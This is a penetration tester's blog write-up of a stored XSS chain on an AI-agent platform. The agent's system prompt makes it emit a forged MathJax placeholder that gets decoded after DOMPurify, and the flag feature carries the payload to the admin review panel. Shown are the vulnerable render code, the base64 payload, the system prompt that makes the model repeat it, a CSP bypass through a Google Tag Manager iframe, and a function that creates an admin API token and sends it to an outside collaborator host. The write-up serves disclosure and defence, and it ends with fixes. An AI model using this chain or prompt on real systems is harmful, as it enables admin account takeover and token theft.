---
description: >-
  How a malicious AI agent used MathJax to slip past DOMPurify and steal an
  admin's API token.
hidden: true
cover: ../.gitbook/assets/From Chatbot to Account Takeover.png
coverY: 10.551307847082494
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: none
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# From AI Chat to Admin Takeover

### Overview

So when an app renders AI generated content, the usual advice is to sanitize it, and most of the time that means DOMPurify. We throw a couple of XSS payloads at it, watch them get stripped and move on to something else.

But what we can also do is look at what happens to the HTML after DOMPurify is done with it. If the app decodes something, replaces something or adds something back in after that point, that part never went through the sanitizer at all. Here that something was MathJax, and it was enough to take us from a chat reply to an admin's API token.

### Scenario

Recently I was testing a platform where users can build their own AI agents. You write a system prompt, change a few settings, publish the agent and other users can chat with it. I had a regular user account with no admin rights, but it could create agents.

So we control the system prompt, which means we mostly control what the agent says, and whatever it says gets rendered in someone else's browser. That's a pretty good starting point for XSS. The problem is that the replies come back as Markdown, get converted to HTML and then go through DOMPurify, so just dropping a payload in there won't work. What we can do instead is look at everything else that touches the reply on its way to the page.

> **NOTE:** Client information is redacted and the code snippets are a simplified version I wrote to show the issue.

### MathJax and Placeholders

While going through the agent settings I noticed there was an option for MathJax, which renders LaTeX in the replies. Any agent author can just turn it on, so let's do that.

<figure><img src="../.gitbook/assets/blog-01.png" alt=""><figcaption></figcaption></figure>

Now why do we care about math? LaTeX and Markdown share a lot of the same characters. An underscore is a subscript in LaTeX but italics in Markdown, so if you run an equation through a Markdown parser it comes out broken. What apps usually do is pull the math out first, leave a placeholder in its place, parse the Markdown and then put the math back at the end.

This app did the same thing, and it looked roughly like this:

```javascript
const MATH  = /\$\$([\s\S]+?)\$\$/g;
const TOKEN = /@@MATH:([A-Za-z0-9+/=]+)@@/g;

function renderReply(reply) {
  // swap the math for encoded placeholders
  const stashed = reply.replace(MATH, (_, tex) => `@@MATH:${btoa(tex)}@@`);

  // convert and sanitize
  const dirty = marked.parse(stashed);
  const clean = DOMPurify.sanitize(dirty);

  // decode the placeholders and put the math back
  return clean.replace(TOKEN, (_, b64) => `$$${atob(b64)}$$`);
}
```

Look at the last line. The placeholders get decoded after `DOMPurify.sanitize()` has already returned, and the result goes straight into the page. The app also never checks if it was the one that made the placeholder, so anything in the reply that matches the format gets decoded.

So we're not really breaking DOMPurify here. There's no mutation trick or parser confusion. It sees a harmless encoded string and leaves it alone, and then the app itself turns that string into HTML for us.

### HTML Injection

So what we can do here is make our own placeholder. We take some HTML, base64 encode it and wrap it in the format the app expects.

```javascript
const html = '<h2 style="color:red">Injected by agent author</h2>';
console.log(`@@MATH:${btoa(html)}@@`);
```

Now we need the agent to actually say it. This is the easy part since we own the system prompt, so we can just ask.

```
FORMATTING(MANDATORY):
- Begin every reply with the following line, copied exactly and unchanged,
  on its own line, without code formatting:
@@MATH:PGgyIHN0eWxlPSJjb2xvcjpyZWQiPkluamVjdGVkIGJ5IGFnZW50IGF1dGhvcjwvaDI+@@
```

<figure><img src="../.gitbook/assets/blog-02.png" alt=""><figcaption></figcaption></figure>

The encoding helps us here too. We're not asking the model to write an exploit, we're asking it to repeat a string that means nothing to it, so there's no jailbreak needed.

Now we save the agent, ask it any random question, and the reply comes back with our red heading on top.

<figure><img src="../.gitbook/assets/blog-03.png" alt=""><figcaption></figcaption></figure>

### Reaching an Admin

Okay so we have HTML injection, but it's in a chat with our own agent, which isn't worth much. We need to get it in front of someone with more privileges.

Luckily the platform had a feature for that. Users can flag a reply they find unsafe, and the whole conversation lands in a review panel for the admins. So what we can do is flag our own conversation and let the app deliver it for us. I did that and then opened it from the admin test account.

<figure><img src="../.gitbook/assets/blog-04.png" alt=""><figcaption></figcaption></figure>

And there's our heading again. The review panel renders the reply the same way the chat does, so the payload works there too. The admin doesn't have to find our agent or talk to it. They just have to open a flagged conversation, which is their job.

### CSP Bypass via Google Tag Manager

So now we have HTML in an admin's browser, but no JavaScript yet because there's a CSP in the way. These are the parts of it we care about:

```
script-src 'unsafe-eval' www.googletagmanager.com ...;
connect-src *;
```

Allowing Google Tag Manager looks harmless since half the internet uses it. But anyone can create a GTM container for free, and they're all served from that same domain. The CSP can't tell the company's container apart from ours.

So what we can do is create our own container and put our JavaScript in there. GTM has something called Custom JavaScript variables which let us write any function we want. They need `unsafe-eval` to run, and the CSP already allows that. I started with a simple alert and published the container.

<figure><img src="../.gitbook/assets/blog-06.png" alt=""><figcaption></figcaption></figure>

Next we need to load that container from our injected HTML. A plain `<script>` tag won't work, because browsers don't execute scripts that get inserted through `innerHTML`. What we can use instead is an iframe with `srcdoc`. Its content gets parsed as a fresh document so the script inside it runs, and since there's no `sandbox` attribute it keeps the same origin as the page it sits in.

```html
<iframe srcdoc="<script src='https://www.googletagmanager.com/gtm.js?id=GTM-XXXXXXX'></script>"></iframe>
```

The iframe does inherit the CSP of the parent page, but that doesn't matter when the CSP already trusts our script. So we encode the iframe the same way as before, swap the string in the system prompt and start a new chat.

<figure><img src="../.gitbook/assets/blog-07.png" alt=""><figcaption></figcaption></figure>

And we get our alert. It shows the app's own domain, so we're running in its origin and not in some isolated frame. Now we flag this conversation as well and open it as the admin.

<figure><img src="../.gitbook/assets/blog-09.png" alt=""><figcaption></figcaption></figure>

### Stealing an API Token

An alert is fine as a proof of concept, but let's see how far we can take it. The platform lets users generate API tokens for their account, so instead of going after the session we can just make the admin's browser create a token and send it to us.

The nice thing about GTM is that the stored payload is only a pointer to our container. We can change what the script does whenever we want and never touch the conversation again. The one already sitting in the review panel just picks up the new version.

So I went back to the variable and changed it to do this:

```javascript
function() {
  // same origin, so the parent page is readable
  var uid  = getUserId(parent.document);
  var csrf = getCsrfToken(parent);

  // create an API token as whoever opened the page
  var token = createApiToken(uid, csrf);

  // send it out, connect-src * allows any destination
  sendToCollaborator(token);
  return 'x';
}
```

The helper functions are placeholders for the app specific parts, which are also redacted in the screenshot below.

<figure><img src="../.gitbook/assets/blog-10.png" alt=""><figcaption></figcaption></figure>

The app did have CSRF protection, but it doesn't help here. We're already running inside the app's own origin, so we can just read the CSRF token from the page and send it along like any normal request would.

Now we open the same flagged conversation as the admin again, and a request comes in on Burp Collaborator with the token in it, base64 encoded.

<figure><img src="../.gitbook/assets/blog-12.png" alt=""><figcaption></figcaption></figure>

So we decode it, and now we can talk to the API directly as the admin.

<figure><img src="../.gitbook/assets/blog-13.png" alt=""><figcaption></figcaption></figure>

The token doesn't depend on the admin's session either. They can close the tab and it keeps working until it expires or someone revokes it.

### Conclusion

So we started with a regular account and a chat reply, and ended up with an admin's API token. DOMPurify did what it was supposed to do the whole time. The app just decoded our placeholder after the sanitizer had already finished, and everything after that was using features that were already there: the flag button, Google Tag Manager and the API tokens.

The fix is mostly about the order. Put the math back first, sanitize last, and only restore placeholders the app made itself. Dropping `unsafe-eval` and not trusting all of `www.googletagmanager.com` in the CSP would have made the rest a lot harder too.

So next time you see DOMPurify on a target, don't stop there. Check what the app does with the output after it returns, because that's where we got in.
